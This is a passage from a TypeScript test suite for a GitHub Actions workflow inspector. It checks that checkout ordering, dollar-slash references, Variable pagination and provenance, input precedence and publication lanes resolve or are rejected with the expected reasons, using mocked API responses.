  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40) }], binding: 'replacement' });
  await expect(f.inspect()).resolves.toHaveProperty('approvals');
});
it('publisher-inventory-C29: a nested shell checkout cannot execute a reviewed root decoy', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'vendor' }], mode: 'shell' });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C29: a nested shell checkout binds its own relative program', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'vendor' }],
    mode: 'shell', binding: 'replacement' });
  await expect(f.inspect()).resolves.toHaveProperty('approvals');
});
it('publisher-inventory-C27: a nested checkout cannot replace an otherwise bound local Node dependency', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'local/nested' }], mode: 'import' });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C29: an unrelated nested checkout preserves the bound root action', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'other' }] });
  await expect(f.inspect()).resolves.toHaveProperty('approvals');
});
it('publisher-inventory-C29: a later parent checkout removes an earlier nested action binding', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'vendor' },
    { ref: '1'.repeat(40) }], localDirectory: 'vendor', binding: 'replacement', replacementActionAtRoot: true });
  await expect(f.inspect()).rejects.toMatchObject({ reason: expect.stringMatching(/^(?:binding-mismatch|unresolved-closure)$/u) });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C29: a later parent checkout binds the restored root action', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'vendor' },
    { ref: '1'.repeat(40) }], localDirectory: 'vendor' });
  await expect(f.inspect()).resolves.toHaveProperty('approvals');
});
it.each(['workspace', 'external', 'self'] as const)(
  'publisher-inventory-C27: a recursive shell retains the %s Action owner path separately from its workspace program', async recursiveOwner => {
    const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: 'vendor' }], recursiveOwner });
    await expect(f.inspect()).resolves.toHaveProperty('approvals');
  });
it.each([false, 'false', 'False', 'FALSE', ' false ', 'invalid'])(
  'publisher-inventory-C29: workspace replacement cannot claim cleanup for clean=%p', async clean => {
    const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), clean }], binding: 'replacement' });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });
it.each([true, 'true', 'True', 'TRUE', ' True '])(
  'publisher-inventory-C29: workspace replacement retains supported true cleanup input %p', async clean => {
    const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), clean }], binding: 'replacement' });
    await expect(f.inspect()).resolves.toHaveProperty('approvals');
  });
it('publisher-inventory-C29: a checkout expression cannot be interpreted as a literal workspace path', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40), path: '${{ github.repository }}' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it.each([
  { name: 'later root replaces local metadata and post source', path: undefined, allowed: false },
  { name: 'later restoration cannot cover an intervening post replacement', path: undefined, restore: true, allowed: false },
  { name: 'later nested checkout replaces a post dependency', path: 'local/nested', postImport: true, allowed: false },
  { name: 'unrelated later checkout preserves local post source', path: 'other', allowed: true },
  { name: 'external immutable post retains its source', path: undefined, localSource: 'external', allowed: true },
  { name: 'self-source post retains its source', path: undefined, localSource: 'self', allowed: true },
] as const)('publisher-inventory-C28: deferred post workspace remains bound: $name', async row => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }], post: true,
    postImport: 'postImport' in row && row.postImport,
    localSource: 'localSource' in row ? row.localSource : undefined,
    restoreCheckout: 'restore' in row && row.restore,
    afterCheckout: { ref: '4'.repeat(40), ...(row.path ? { path: row.path } : {}) } });
  if (row.allowed) await expect(f.inspect()).resolves.toHaveProperty('approvals');
  else {
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
});

it('publisher-inventory-C29: an actual checkout call without a literal immutable ref cannot authorize local execution', async () => {
  for (const ref of ['', '        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n']) {
    const action = 'name: Checkout fixture\nruns:\n  using: node24\n  main: main.js\n';
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: actions/checkout@${'1'.repeat(40)}\n${ref}      - uses: ./action\n`,
      programs: [{ id: 'checkout', path: 'action.yml', kind: 'action', content: action },
        { id: 'checkout-main', path: 'main.js', kind: 'node-entrypoint', content: 'console.log("fixture only");\n' }],
      edges: [{ from: 'workflow-ci', to: 'checkout', role: 'uses:inspect:1' }, { from: 'checkout', to: 'checkout-main', role: 'main' }] });
    for (const unit of f.document.units.filter(u => u.id.startsWith('checkout'))) { unit.repository = 'actions/checkout'; unit.repositoryId = 71; }
    f.seal(); const original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, p) => {
      if (p.owner !== 'actions' || p.repo !== 'checkout') return original(route, p);
      if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'actions/checkout' } };
      return original(route, { ...p, owner: 'owner', repo: 'project' });
    });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r, p]) => r.endsWith('/git/blobs/{file_sha}') && p.owner === 'actions')).toBe(true);
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  }
});
it.each(['root action', 'action', 'reusable workflow'] as const)(
  'publisher-inventory-C29: documented dollar-slash %s binds the containing source without checkout', async kind => {
    const action = kind !== 'reusable workflow', path = kind === 'root action' ? 'action.yml'
      : action ? 'action/action.yml' : '.github/workflows/reusable.yml';
    const content = fixturePosixShells(action ? 'name: Fixture\nruns:\n  using: composite\n  steps:\n    - run: printf reviewed\n      shell: bash\n'
      : 'on:\n  workflow_call: {}\njobs:\n  child:\n    steps:\n      - run: printf reviewed\n');
    const f = fixture({ workflow: action ? `on: push\njobs:\n  inspect:\n    steps:\n      - uses: ${kind === 'root action' ? '$/' : '$/action'}\n`
      : `on: push\njobs:\n  inspect:\n    uses: $/${path}\n`,
    programs: [{ id: 'called', path, kind: action ? 'composite-action' : 'reusable-workflow', content },
      { id: 'called-shell', path, kind: 'shell-program', content }],
    edges: [{ from: 'workflow-ci', to: 'called', role: action ? 'uses:inspect:1' : 'uses:inspect' },
      { from: 'called', to: 'called-shell', role: action ? 'run:composite:1' : 'run:child:1' }] });
    if (!action) {
      f.document.workflows.push({ path, mode: '100644', blob: blob(content), contentSha256: hash(content),
        entryUnits: ['workflow-reusable'], disposition: 'non-producer' });
      f.document.units.push({ ...f.document.units.find(unit => unit.id === 'called')!, id: 'workflow-reusable', kind: 'workflow' });
      f.document.edges.push({ from: 'workflow-reusable', to: 'called-shell', role: 'run:child:1' });
      f.document.workflowSetSha256 = publisherInventoryWorkflowSetSha256(f.document.workflows);
      // The direct-adapter observation must agree with the fresh tree scan
      // performed by inspectComplete for this destination-local workflow.
      f.observed.workflows.push({ path, mode: '100644', content });
      f.seal();
    }
    const snapshot = await f.inspectComplete();
    expect(planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });
it('publisher-inventory-C29: nested dollar-slash uses the external containing repository and commit', async () => {
  const commit = 'a'.repeat(40), path = '.github/workflows/reusable.yml', actionPath = 'action/action.yml';
  const reusable = 'on:\n  workflow_call: {}\njobs:\n  child:\n    steps:\n      - uses: $/action\n';
  const action = 'name: Fixture\nruns:\n  using: composite\n  steps:\n    - run: printf reviewed\n      shell: bash\n';
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    uses: owner/reuse/${path}@${commit}\n`,
    programs: [{ id: 'reusable', path, kind: 'reusable-workflow', content: reusable },
      { id: 'action', path: actionPath, kind: 'composite-action', content: action },
      { id: 'action-shell', path: actionPath, kind: 'shell-program', content: action }],
    edges: [{ from: 'workflow-ci', to: 'reusable', role: 'uses:inspect' },
      { from: 'reusable', to: 'action', role: 'uses:child:1' },
      { from: 'action', to: 'action-shell', role: 'run:composite:1' }] });
  f.files.delete(path);
  const targetTree = f.retain(f.files), externalTree = f.retain(new Map([[path, reusable], [actionPath, action]]));
  f.commits.set(f.proposal.destination.head, targetTree); f.commits.set(commit, externalTree);
  f.document.destination.tree = f.observed.tree = targetTree;
  for (const unit of f.document.units) {
    if (unit.id === 'workflow-ci') unit.tree = targetTree;
    else Object.assign(unit, { repository: 'owner/reuse', repositoryId: 71, commit, tree: externalTree });
  }
  f.seal(); const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.owner !== 'owner' || parameters.repo !== 'reuse') return original(route, parameters);
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'owner/reuse' } };
    return original(route, { ...parameters, repo: 'project' });
  });
  const snapshot = await f.inspectComplete();
  expect(planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
  // Identical bytes really exist in the destination, but they are not the
  // action selected by the external reusable workflow's self reference.
  for (const unit of f.document.units.filter(u => u.id.startsWith('action'))) Object.assign(unit,
    { repository: 'owner/project', repositoryId: f.observed.target.id, commit: f.proposal.destination.head, tree: targetTree });
  f.seal(); await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  const differentCommit = 'b'.repeat(40); f.commits.set(differentCommit, externalTree);
  for (const unit of f.document.units.filter(u => u.id.startsWith('action'))) Object.assign(unit,
    { repository: 'owner/reuse', repositoryId: 71, commit: differentCommit, tree: externalTree });
  f.seal(); await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it.each(['$/action@main', `$/action@${'1'.repeat(40)}`, '$/../action'])(
  'publisher-inventory-C29: invalid dollar-slash source reference is rejected: %s', async reference => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: ${reference}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action',
      content: 'name: Fixture\nruns:\n  using: composite\n  steps: []\n' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C30: unavailable Variables stay unresolved before any independent approval is considered', async () => {
  const f = fixture({ workflow: 'on: push\nenv:\n  SELECTOR: ${{ vars.SELECTOR }}\njobs:\n  inspect:\n    steps: []\n' });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/actions/organization-variables'))).toBe(true);
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(['empty shared namespace', 'shared organization value', 'later pages and repository override'] as const)(
  'publisher-inventory-C30: repository-scoped organization Variables need no global organization access: %s', async scenario => {
    const organization = scenario === 'empty shared namespace' ? [] : scenario === 'shared organization value'
      ? [{ name: 'MODE', value: 'controlled-organization' }]
      : [{ name: 'MODE', value: 'controlled-organization' }, ...Array.from({ length: 30 }, (_, n) => ({ name: `ORG_${n}`, value: `controlled-${n}` }))];
    const repository = scenario === 'later pages and repository override' ? [{ name: 'MODE', value: 'controlled-repository' }] : [];
    const expected = { ...Object.fromEntries(organization.map(v => [v.name, { origin: 'organization-variable' as const, value: v.value }])),
      ...Object.fromEntries(repository.map(v => [v.name, { origin: 'repository-variable' as const, value: v.value }])) };
    const f = variableFixture({ repository, expected }), original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, parameters) => {
      if (route.startsWith('GET /orgs/')) throw { status: 403 };
      if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables') return { data: { total_count: organization.length,
        variables: organization.slice((Number(parameters.page) - 1) * 30, Number(parameters.page) * 30) } };
      return original(route, parameters);
    });
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    expect(f.request.mock.calls.some(([r]) => r.startsWith('GET /orgs/'))).toBe(false);
    expect(f.request.mock.calls.filter(([r]) => r.endsWith('/organization-variables')).map(([, p]) => p.page))
      .toEqual(scenario === 'later pages and repository override' ? [1, 2] : [1]);
    expect(JSON.stringify(f.document)).not.toContain('controlled-organization');
    expect(JSON.stringify(f.document)).not.toContain('controlled-repository');
  });
it('publisher-inventory-C30: complete shared and local later pages determine effective Variable provenance', async () => {
  const organization = Array.from({ length: 31 }, (_, n) => ({ name: `SHARED_${n}`, value: `controlled-organization-${n}` }));
  const repository = Array.from({ length: 31 }, (_, n) => ({ name: `LOCAL_${n}`, value: `controlled-local-${n}` }));
  const expected = { ...Object.fromEntries(organization.map(v => [v.name, { origin: 'organization-variable' as const, value: v.value }])),
    ...Object.fromEntries(repository.map(v => [v.name, { origin: 'repository-variable' as const, value: v.value }])) };
  const f = variableFixture({ organization, repository, expected });
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  for (const route of ['GET /repos/{owner}/{repo}/actions/variables', 'GET /repos/{owner}/{repo}/actions/organization-variables']) {
    expect(f.request.mock.calls.filter(([r]) => r === route).map(([, p]) => p.page)).toEqual([1, 2]);
  }
  expect(f.request.mock.calls.some(([r]) => r.startsWith('GET /orgs/'))).toBe(false);
  expect(JSON.stringify(f.document)).not.toContain('controlled-organization-30');
  expect(JSON.stringify(f.document)).not.toContain('controlled-local-30');
});
it.each(['newly shared', 'no longer shared', 'changed shared value'] as const)(
  'publisher-inventory-C30: changed provider-shared namespace invalidates prior evidence: %s', async change => {
    const organization = [{ name: 'MODE', value: 'controlled-original' }];
    const f = variableFixture({ organization, expected: { MODE: { origin: 'organization-variable', value: 'controlled-original' } } });
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    if (change === 'newly shared') organization.push({ name: 'NEW_MODE', value: 'controlled-new' });
    else if (change === 'no longer shared') organization.pop();
    else organization[0].value = 'controlled-changed';
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
    expect(f.request.mock.calls.some(([r]) => r.startsWith('GET /orgs/'))).toBe(false);
  });
it('publisher-inventory-C30: a user-owned repository reads its complete local Variables without organization authority', async () => {
  const f = variableFixture({ ownerType: 'User', repository: [{ name: 'mode', value: 'controlled-user' }],
    expected: { MODE: { origin: 'repository-variable', value: 'controlled-user' } } });
  await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
  expect(f.request.mock.calls.some(([r]) => r.startsWith('GET /orgs/'))).toBe(false);
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/organization-variables'))).toBe(false);
});
it.each([
  { name: 'non-object Variable', organization: [null] },
  { name: 'missing Variable name', organization: [{ value: 'controlled', visibility: 'all' }] },
  { name: 'missing shared Variable value', organization: [{ name: 'MODE' }] },
  { name: 'duplicate folded organization name', organization: [{ name: 'MODE', value: 'controlled', visibility: 'all' }, { name: 'mode', value: 'other', visibility: 'all' }] },
  { name: 'unsafe Variable name', repository: [{ name: 'invalid/name', value: 'controlled' }] },
  { name: 'non-string value', repository: [{ name: 'MODE', value: 7 }] },
  { name: 'oversized value', repository: [{ name: 'MODE', value: 'x'.repeat(30_001) }] },
  { name: 'duplicate folded repository name', repository: [{ name: 'MODE', value: 'controlled' }, { name: 'mode', value: 'other' }] },
  { name: 'non-object repository Variable', repository: [null] },
  { name: 'unsupported owner category', ownerType: 'Enterprise' },
  { name: 'unsafe shared Variable name', organization: [{ name: 'invalid/name', value: 'controlled' }] },
  { name: 'non-string shared Variable value', organization: [{ name: 'MODE', value: 7 }] },
  { name: 'aggregate Variable value limit', repository: Array.from({ length: 9 }, (_, n) => ({ name: `MODE_${n}`, value: 'x'.repeat(30_000) })) },
])('publisher-inventory-C30: malformed Variable facts remain unresolved: $name', async row => {
  const f = variableFixture(row);
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it.each(['denied', 'missing total', 'over limit total', 'non-array', 'overfull page', 'short incomplete page', 'excess results', 'changed total'] as const)(
  'publisher-inventory-C30: incomplete repository-shared organization pagination never becomes absence: %s', async fault => {
    const organization = Array.from({ length: 31 }, (_, n) => ({ name: `SHARED_${n}`, value: `controlled-${n}` }));
    const f = variableFixture({ organization, response: (route, p, data) => {
      if (route !== 'GET /repos/{owner}/{repo}/actions/organization-variables') return data;
      if (fault === 'denied') throw { status: 403 };
      const page = data as { total_count: number; variables: unknown[] };
      if (fault === 'missing total') return { variables: page.variables };
      if (fault === 'over limit total') return { ...page, total_count: 1001 };
      if (fault === 'non-array') return { total_count: 31, variables: {} };
      if (fault === 'overfull page') return { total_count: 31, variables: organization };
      if (fault === 'short incomplete page') return { total_count: 31, variables: page.variables.slice(0, 1) };
      if (fault === 'excess results') return { ...page, total_count: 0 };
      return p.page === 1 ? page : { ...page, total_count: 32 };
    } });
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews') || r.startsWith('GET /orgs/'))).toBe(false);
  });
it('publisher-inventory-C30: same-valued repository override still changes organization provenance and approval', async () => {
  const repository: { name: string; value: string }[] = [];
  const f = variableFixture({ organization: [{ name: 'MODE', value: 'controlled-same' }], repository,
    expected: { MODE: { origin: 'organization-variable', value: 'controlled-same' } } });
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  repository.push({ name: 'MODE', value: 'controlled-same' });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});
it.each(['denied', 'missing total', 'over limit total', 'non-array', 'overfull page', 'short incomplete page', 'excess results', 'changed total'] as const)(
  'publisher-inventory-C30: incomplete Variable pagination never becomes absence: %s', async fault => {
    const variables = Array.from({ length: 31 }, (_, n) => ({ name: `MODE_${n}`, value: `controlled-${n}` }));
    const f = variableFixture({ repository: variables, response: (route, p, data) => {
      if (route !== 'GET /repos/{owner}/{repo}/actions/variables') return data;
      if (fault === 'denied') throw { status: 403 };
      const page = data as { total_count: number; variables: unknown[] };
      if (fault === 'missing total') return { variables: page.variables };
      if (fault === 'over limit total') return { ...page, total_count: 1001 };
      if (fault === 'non-array') return { total_count: 31, variables: {} };
      if (fault === 'overfull page') return { total_count: 31, variables };
      if (fault === 'short incomplete page') return { total_count: 31, variables: page.variables.slice(0, 1) };
      if (fault === 'excess results') return { ...page, total_count: 0 };
      return p.page === 1 ? page : { ...page, total_count: 32 };
    } });
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it.each(['repository-variable', 'organization-variable'] as const)(
  'publisher-inventory-C30: a direct Variable input retains its effective %s provenance', async origin => {
    const definition = '${{ vars.MODE }}', workflow = `on: push\nenv:\n  MODE: ${definition}\njobs:\n  inspect:\n    steps: []\n`;
    const f = fixture({ workflow }), source = f.document.units.find(u => u.id === 'workflow-ci')!;
    const variables = { MODE: { origin, value: origin === 'repository-variable' ? 'repository-mode' : 'organization-mode' } };
    const anchor = { workflow: workflowPath, job: '', step: 0, input: 'env:MODE', origin };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 }, definition, effectiveEnvironment: { MODE: definition }, callerInputs: {},
      variables: { effectiveVariablesSha256: publisherInventorySha256(variables) } }) });
    bindVariableContext(f, variables);
    const original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, parameters) => {
      if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables') return { data: { total_count: 1,
        variables: [{ name: 'mode', value: 'organization-mode', visibility: 'private' }] } };
      if (route === 'GET /repos/{owner}/{repo}/actions/variables') return { data: { total_count: origin === 'repository-variable' ? 1 : 0,
        variables: origin === 'repository-variable' ? [{ name: 'MODE', value: 'repository-mode' }] : [] } };
      return original(route, parameters);
    });
    await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
    expect(JSON.stringify(f.document)).not.toContain(variables.MODE.value);
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });
it.each([
  { name: 'repository JSON overrides organization, env and with', repository: 'repository', organization: 'organization', env: true, provided: true, expected: 'repository' },
  { name: 'organization JSON overrides env and with', organization: 'organization', env: true, provided: true, expected: 'organization' },
  { name: 'step env overrides job, workflow and with', env: true, provided: true, expected: 'step' },
  { name: 'explicit with overrides manifest default', env: false, provided: true, expected: 'provided' },
  { name: 'manifest default is retained when with is absent', env: false, provided: false, expected: 'manifest-default' },
  { name: 'provided input name is case-insensitive', env: false, provided: true, inputName: 'MODE', expected: 'provided' },
])('publisher-inventory-C30: bound Action precedence, $name', async configuration => {
  const manifest = 'name: Fixture\ninputs:\n  mode:\n    default: manifest-default\n  token:\n    description: Credential unused by this controlled program\nruns:\n  using: node24\n  main: main.js\n';
  // Only this authored controlled program is executed as an independent test
  // oracle. The production inspector never executes repository programs.
  const program = "const values = JSON.parse(process.env.INPUT_VARS_JSON || '{}');\n"
    + "module.exports = values.MODE || process.env.MODE || process.env.INPUT_MODE || 'fallback';\n";
  // Even the fallback path must not inherit an unreviewed runner MODE.
  const rootEnv = { INPUT_VARS_JSON: '${{ toJSON(vars) }}', MODE: configuration.env ? 'workflow' : '' };
  const jobEnv = configuration.env ? { MODE: 'job' } : {}, stepEnv = configuration.env ? { MODE: 'step' } : {};
  const provided = { ...(configuration.provided ? { [configuration.inputName ?? 'mode']: 'provided' } : {}), token: '${{ secrets.PAT }}' };
  const workflow = `on: push\nenv: ${JSON.stringify(rootEnv)}\njobs:\n  inspect:\n    env: ${JSON.stringify(jobEnv)}\n    steps:\n`
    + `      - uses: owner/project/action@${'1'.repeat(40)}\n        env: ${JSON.stringify(stepEnv)}\n        with: ${JSON.stringify(provided)}\n`;
  const f = fixture({ workflow, programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: manifest },
    { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: program }],
  edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }] });
  const variables = { ...(configuration.organization ? { MODE: { origin: 'organization-variable' as const, value: configuration.organization } } : {}),
    ...(configuration.repository ? { MODE: { origin: 'repository-variable' as const, value: configuration.repository } } : {}) };
  const witness = { effectiveVariablesSha256: publisherInventorySha256(variables) };
  const source = f.document.units.find(u => u.id === 'workflow-ci')!, action = f.document.units.find(u => u.id === 'action')!;
  const bind = (unit: typeof source, job: string, step: number, kind: 'env' | 'with', name: string, definition: unknown,
    origin: SetupPublisherInventoryDocument['inputs'][number]['origin'], effectiveEnvironment: Record<string, unknown>) => {
    const anchor = { workflow: workflowPath, job, step, input: `${kind}:${name}`, origin };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
        path: unit.path, contentSha256: unit.contentSha256 }, definition, effectiveEnvironment, callerInputs: {}, variables: witness }) });
  };
  for (const [name, definition] of Object.entries(rootEnv)) bind(source, '', 0, 'env', name, definition,
    name === 'INPUT_VARS_JSON' ? 'input-vars-json' : 'workflow-env', rootEnv);
  const jobEnvironment = { ...rootEnv, ...jobEnv }, stepEnvironment = { ...jobEnvironment, ...stepEnv };
  for (const [name, definition] of Object.entries(jobEnv)) bind(source, 'inspect', 0, 'env', name, definition, 'job-env', jobEnvironment);
  for (const [name, definition] of Object.entries(stepEnv)) bind(source, 'inspect', 1, 'env', name, definition, 'step-env', stepEnvironment);
  for (const [name, definition] of Object.entries(provided)) bind(source, 'inspect', 1, 'with', name, definition,
    name === 'token' ? 'symbolic-secret' : 'literal', stepEnvironment);
  if (!configuration.provided) bind(action, 'inspect', 1, 'with', 'mode', 'manifest-default', 'default', stepEnvironment);
  bindVariableContext(f, variables); const original = f.request.getMockImplementation()!;
  let repositoryValue = configuration.repository;
  f.request.mockImplementation(async (route, parameters) => {
    if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables') return { data: { total_count: configuration.organization ? 1 : 0,
      variables: configuration.organization ? [{ name: 'MODE', value: configuration.organization, visibility: 'private' }] : [] } };
    if (route === 'GET /repos/{owner}/{repo}/actions/variables') return { data: { total_count: repositoryValue ? 1 : 0,
      variables: repositoryValue ? [{ name: 'MODE', value: repositoryValue }] : [] } };
    return original(route, parameters);
  });
  const fact = await f.inspect(); expect(fact.approvals).toEqual([{ actorId: 17, actorLogin: 'reviewer', reviewId: 101 }]);
  for (const credential of ['controlled-first-credential', 'controlled-second-credential']) {
    const state = { module: { exports: undefined as unknown }, process: { env: { INPUT_MODE: configuration.provided ? 'provided' : 'manifest-default',
      ...(configuration.env ? { MODE: 'step' } : {}), INPUT_TOKEN: credential,
      INPUT_VARS_JSON: JSON.stringify(Object.fromEntries(Object.entries(variables).map(([name, value]) => [name, value.value]))) } } };
    runInNewContext(program, state); expect(state.module.exports).toBe(configuration.expected);
    expect(JSON.stringify(f.document)).not.toContain(credential); expect(JSON.stringify(fact)).not.toContain(credential);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET ') && !/secrets/.test(route))).toBe(true);
  if (configuration.repository) {
    repositoryValue = 'changed-source-value';
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  }
});
it('publisher-inventory-C31: a floating tag remains unresolved despite binding one committed implementation', async () => {
  const f = fixture({ workflow: 'on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@v1\n',
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: 'name: Fixture\nruns:\n  using: composite\n  steps: []\n' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});
it('publisher-inventory-C32: an observable foreign publisher wins over a purpose-approved compatible claim', async () => {
  const f = fixture({ workflow: 'on: push\njobs:\n  inspect:\n    steps:\n      - run: publish_bugbot_status_card_action\n' });
  f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C33: a reachable direct status-card writer outside the lane stays incompatible despite approval', async () => {
  const f = nodeAction('client.issues.updateComment({body: "<!-- copilot:bugbot-status -->"});\n');
  for (const disposition of ['non-producer', 'serialized-producer'] as const) {
    f.document.workflows[0].disposition = disposition; f.seal();
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  }
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C34: source-complete reviewed writing code requires the shared preserved publication lane', async () => {
  const lane = 'concurrency:\n  group: copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}\n  queue: max\n  cancel-in-progress: false\n';
  const f = trustedPublisherWriter(lane);
  await expect(f.inspect()).resolves.toMatchObject({ workflows: [{ path: workflowPath, disposition: 'serialized-producer' }] });
  for (const broken of [lane.replace('max', 'single'), lane.replace('false', 'true'), lane.replace('copilot-bugbot-status-', 'another-lane-')]) {
    const invalid = trustedPublisherWriter(broken);
    await expect(invalid.inspect()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  }
});
it.each([
  { name: 'workflow lane does not serialize sibling writer jobs', root: true, jobs: [false, false], allowed: false },
  { name: 'one job lane does not serialize its sibling writer', root: true, jobs: [true, false], allowed: false },
  { name: 'both writer jobs share a preserving job lane', root: false, jobs: [true, true], allowed: true },
])('publisher-inventory-C34: $name', async row => {
  const root = row.root ? 'concurrency:\n  group: copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}\n  queue: max\n  cancel-in-progress: false\n' : '';
  const f = trustedPublisherWriter(root, row.jobs);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
